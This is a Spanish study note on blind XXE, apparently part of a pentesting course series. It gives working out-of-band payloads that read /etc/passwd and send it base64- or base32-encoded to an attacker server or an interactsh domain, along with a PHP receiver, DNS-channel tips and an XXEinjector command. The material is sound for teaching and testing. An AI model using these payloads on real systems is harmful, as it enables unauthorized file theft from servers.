---
tags:
  - Web/Red-Team
  - Pentesting/Explotacion
  - XXE
Descripción: "Hacer que el servidor te envíe el fichero cuando no ves nada: el canal HTTP, el canal DNS con sus límites reales, y por qué a veces no llega el callback"
Fecha de actualización: 2026-12-11
Nota previa: "[[17 - Divulgación avanzada de archivos]]"
Nota siguiente: "[[18b - XInclude y XXE sin control del DOCTYPE]]"
Area: "[[XXE.base|XXE]]"
---

El caso más duro: la app **no refleja** ninguna entidad **ni** muestra errores. Estamos completamente a ciegas. La solución es <mark style="background: #ADCCFFA6;">Out-of-band (OOB) Data Exfiltration</mark>: hacer que el servidor nos **envíe** el contenido del fichero a nuestra máquina por un canal lateral. La misma idea que en [[09 - Exfiltración Out-of-Band por DNS|SQLi ciega OOB]], [[00 - Introducción a Command Injection|command injection ciega]] o [[05 - Descubrimiento de XSS|blind XSS]].

# El mecanismo OOB

La diferencia con el [[17 - Divulgación avanzada de archivos|error-based]]: en vez de imprimir el fichero en una salida/error, hacemos que el back-end lance una **petición HTTP a nuestro servidor** con el fichero como parámetro. Usamos una parameter entity para leer el fichero (en `base64` con `php://filter`, para no romper la URL) y otra que construye la petición:

```xml
<!ENTITY % file SYSTEM "php://filter/convert.base64-encode/resource=/etc/passwd">
<!ENTITY % oob "<!ENTITY content SYSTEM 'http://OUR_IP:8000/?content=%file;'>">
```

Si el fichero fuera `XXE_SAMPLE_DATA`, `%file` contendría su base64 (`WFhFX1NBTVBMRV9EQVRB`) y el servidor pediría `http://OUR_IP:8000/?content=WFhFX1NBTVBMRV9EQVRB`. Nosotros capturamos y decodificamos.

```mermaid
sequenceDiagram
    participant A as Atacante
    participant T as Servidor (víctima)
    participant S as Nuestro server (8000)
    A->>T: XML con %remote → nuestro xxe.dtd
    T->>S: GET /xxe.dtd
    S-->>T: Define %file (base64) + %oob
    Note over T: Lee /etc/passwd,<br>lo codifica en base64
    T->>S: GET /?content=BASE64_DEL_FICHERO
    S-->>A: Decodifica → contenido del fichero
```

# Montaje

Un receptor PHP que decodifica automáticamente lo que llega:

```php
<?php
if(isset($_GET['content'])){
    error_log("\n\n" . base64_decode($_GET['content']));
}
?>
```

Lo servimos y lanzamos el payload contra la víctima (nótese que solo necesitamos la referencia externa; `&content;` en `<root>` dispara el envío):

```shell-session
$ php -S 0.0.0.0:8000
```

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE email [
  <!ENTITY % remote SYSTEM "http://OUR_IP:8000/xxe.dtd">
  %remote;
  %oob;
]>
<root>&content;</root>
```

En nuestra terminal aparece la petición entrante con el `/etc/passwd` ya decodificado. <mark style="background: #8000E1A6;">Hemos exfiltrado un fichero sin ver **nada** en la respuesta de la app</mark>.

> [!important]+ Exfiltración por DNS
> Si el `HTTP` saliente está filtrado pero el `DNS` no (muy común), coloca los datos como **subdominio**: `DATOS.our.website.com`, y captura con `tcpdump`/un DNS autoritativo propio. Codifica en **`base32`, no en `base64`**: el alfabeto base64 (`+ / =`) no es válido en una etiqueta DNS y el DNS es *case-insensitive* (destruiría la distinción mayús/minús de base64); base32 (`A-Z2-7`) sí sobrevive. En bug bounty, **Burp Collaborator** o **interactsh** automatizan este canal OOB (HTTP + DNS) sin montar infraestructura — ver [[20 - Herramientas para XXE|Herramientas]].

> [!warning]+ Límite del canal DNS
> El DNS tiene un tope de longitud por etiqueta (63 chars) y por nombre (253). Para ficheros grandes hay que **fragmentar** el base64 en varias consultas. Por eso, si el HTTP saliente funciona, es el canal preferido; el DNS es el plan B cuando todo lo demás está bloqueado.

# Burp Collaborator e interactsh: sin montar infraestructura

Montar un servidor y abrir un puerto al mundo es innecesario y, en muchos entornos, imposible. Las dos opciones profesionales dan HTTP y DNS a la vez:

```shell-session
$ interactsh-client -v
[INF] Listing 1 payload for OOB Testing
cg7q4ro0k9pk2b8dt1agr9mxyoyyyyyyn.oast.pro
```

```xml
<!ENTITY % file SYSTEM "php://filter/convert.base64-encode/resource=/etc/passwd">
<!ENTITY % oob "<!ENTITY content SYSTEM 'http://%file;.cg7q4ro0k9pk2b8dt1agr9mxyoyyyyyyn.oast.pro/'>">
```

<mark style="background: #FFB86CA6;">Nótese que el dato va en el **subdominio**, no en la query string</mark>. Eso es deliberado: así el mismo payload funciona por HTTP y, si el HTTP saliente está bloqueado, el servidor sigue resolviendo el nombre y el dato llega por DNS. Un payload, dos canales.

| Opción | Ventaja | Límite |
| - | - | - |
| **Burp Collaborator** | Integrado en Burp, correlaciona la interacción con la petición que la causó | Requiere Burp Pro |
| **interactsh** | Gratis, CLI, autoalojable (`-server`) | Dominios públicos conocidos: <mark style="background: #FFB8EBA6;">algunos WAF los tienen en lista negra</mark> |
| **Servidor propio** | Ningún dominio sospechoso, control total del log | Hay que exponer un puerto y un DNS autoritativo |

La fila del medio importa en bug bounty: si un payload OOB no produce callback, antes de concluir que no hay vulnerabilidad prueba con un dominio propio — `oast.pro` y `oast.fun` están en más listas negras de las que parece.

# Cuando el callback no llega

Este diagnóstico, con el resto de señales del tema, está en [[21 - Playbook de XXE]].

El fallo silencioso es la norma en OOB, y casi siempre es una de estas cinco causas. Conviene descartarlas en orden, de la más barata a la más cara:

| Causa | Cómo distinguirla |
| - | - |
| El DTD externo no se descarga | <mark style="background: #FF5582A6;">Mira tu log: ¿llegó la petición del `.dtd`?</mark> Si no, el parser no resuelve DTD externos y el camino está cerrado |
| Llegó el DTD pero no el dato | El parser resuelve DTD pero bloquea `file://`, o el fichero no existe. Prueba con una ruta que sabes que existe |
| Egress HTTP filtrado | El DNS sí resuelve y el HTTP no: lo ves porque llega la consulta DNS sin la petición HTTP |
| El dato rompe la URL | Un `=` de relleno de base64 o un `/` invalidan el nombre: usa base32, o recorta el relleno |
| Procesamiento asíncrono | El callback llega minutos u horas después, en una cola o un cron. **Espera** antes de descartar |

<mark style="background: #8000E1A6;">La primera fila es el diagnóstico que ahorra más tiempo</mark>: si tu servidor registra la descarga del DTD, el XXE existe y solo falta ajustar el payload; si no la registra, estás peleando con un parser que no va a colaborar y el esfuerzo va mejor empleado en otro endpoint.

La última fila es la que más hallazgos hace perder. En un conversor de documentos o una importación en lote, el XML se parsea cuando el trabajador lo recoge de la cola, no cuando subes el fichero. <mark style="background: #FFB8EBA6;">Deja el listener corriendo y revísalo al día siguiente</mark>.

# Automatización: XXEinjector

Montar el DTD, el receptor y trocear la salida a mano es tedioso. **XXEinjector** (Ruby) automatiza todos los métodos vistos (básico, CDATA, error-based, OOB ciego). Guardas la petición de Burp en un fichero con el marcador `XXEINJECT` y lo lanzas:

```shell-session
$ ruby XXEinjector.rb --host=OUR_IP --httpport=8000 --file=/tmp/xxe.req --path=/etc/passwd --oob=http --phpfilter
```

Los ficheros exfiltrados quedan en `Logs/`. Lo detallamos junto al resto del arsenal en [[20 - Herramientas para XXE|Herramientas para XXE]].

Cerramos XXE con la [[19 - Detección, evasión y prevención de XXE|detección, evasión y prevención]].

> [!info]+ Fuentes de referencia
> - PortSwigger — [Blind XXE with out-of-band interaction](https://portswigger.net/web-security/xxe/blind)
> - XXEinjector — [enjoiz/XXEinjector](https://github.com/enjoiz/XXEinjector)
> - PayloadsAllTheThings — [XXE OOB](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/XXE%20Injection)
> - HTB Academy — *Web Attacks* (base, 2021)
